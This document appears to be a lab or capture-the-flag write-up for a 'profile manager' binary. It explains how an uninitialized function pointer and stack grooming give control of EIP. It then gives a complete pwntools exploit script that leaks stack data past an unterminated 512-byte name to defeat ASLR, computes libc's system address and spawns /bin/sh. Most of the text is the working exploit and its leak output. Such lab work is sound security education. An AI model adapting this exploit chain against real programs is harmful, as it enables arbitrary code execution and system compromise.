## Description
When setting censored, we have a very large buffer which we can use to groom the stack with whatever values we write after the y/n value. When doing a edit_all, the new struct is allocated on the stack, then copied into the global my struct using memcpy. However, if we censor the phone number, the function pointer in `p.print` remains uninitialized, set to whatever was on the stack prior. So we chain these two findings to be able to control the value of EIP. 

However, we still need to defeat ASLR! We can do this because of the way the `stripped_read` function operates. It only null terminates the string if it ends with `\n`. If we enter a name that is equal to the full length of the name field (512 bytes), then we can leak memory on the stack, like so: 
```
[*] Welcome to profile manager
[*] What's your name?
[*] Leaked 36 bytes of memory: 
0xffbfe648
0xf7fbebb0
0xffbfe618
0x804952b
0xffbfe71c
0xf7fe0b60
0xffbfe648
0x80496a2
0x804a1a0
[*] Leaked 25 bytes of memory: 
0x804a187
0xf7f8fd87
0xffbfe618
0x80495b6
0xf7f8fd40
0x804a064
last b'\x01'
[*] Grooming the stack...
[*] triggering crash
```

I calculated the offset to `libc_system` from one of the leaked pointers, and used that when grooming the stack to eventually overwrite EIP. Our argument already points to the `my.phone_number`, which we can just set to `/bin/sh` for simplicity. 
## Exploit

```python
#!/usr/bin/env python3

from pwn import * 
import sys
from time import sleep 

BIN = '/home/lab05/profile/target'
DEBUG = '-d' in sys.argv
SCRIPT = '''
init-pwndbg
b *main+156
c
'''


pty = process.PTY
env = {}
args = [BIN]

def launch(): 
    if DEBUG: 
        return gdb.debug(args, env=env, gdbscript=SCRIPT, stdin=pty, stdout=pty)
    return process(args, env=env, stdin=pty, stdout=pty)

io = launch()

print(io.recvline(timeout=.1).decode())
print(io.recvline(timeout=.1).decode())

def send(data):
    if type(data) != bytes: 
        data = data.encode()
    io.sendline(data)
    sleep(0.01)

def profile(name=b'name', yy=b'9181', mm=b'5678', dd=b'1234', phone=b'/bin/sh', censored=False):
    send(name)
    send(yy)
    send(mm)
    send(dd)
    send(phone)
    send(b'y' if censored else b'n')

def cmd(n): 
    send(f'{n}'.encode())

lname = b'A'*508 + b'LEAK'

def setup(): 
    profile(name=lname)
    io.recvuntil(b'7. Exit\n')

def edit(**kwargs): 
    cmd(6) # edit all 
    profile(**kwargs)
    io.recvuntil(b'7. Exit\n')

def pleak(): 
    cmd(1)
    io.recvuntil(b'LEAK')
    leaked_data = io.recvuntil(b'\nBirthday', drop=True)
    io.recvuntil(b'7. Exit\n')
    
    # parse the leaked stack data
    print(f"[*] Leaked {len(leaked_data)} bytes of memory: ")
    data = []
    for i in range(0, len(leaked_data), 4): 
        if (len(leaked_data) - i) < 4: 
            print('last', leaked_data[i:])
            continue
        d = (unpack(leaked_data[i:i+4]))
        data.append(d)
        print(hex(d))
    return data
    #icmd(6) # edit profile
    #profile(chr(ord('A')+i)*512, censored=True)

def leak(n=1): 
    for i in range(n): 
        edit(name=lname, phone=f'{i}phonenumber{i}', censored=False)
    return pleak()

def crash(): 
    edit(censored=True)
    
    cmd(5) #edit censored
    cmd('n') # make non censored
    cmd(1)

setup()
data = pleak()
data = leak()
some_pointer = data[1]
libc_system = some_pointer - 0x1e1957
#send('')

import random
random.seed(123)

# groom the stack 
print(f'[*] Grooming the stack...')
cmd(5)
payload = b'y' + cyclic(439) + p32(libc_system)
send(payload)

#io.interactive()
print('[*] triggering crash')
crash()
io.interactive()

```
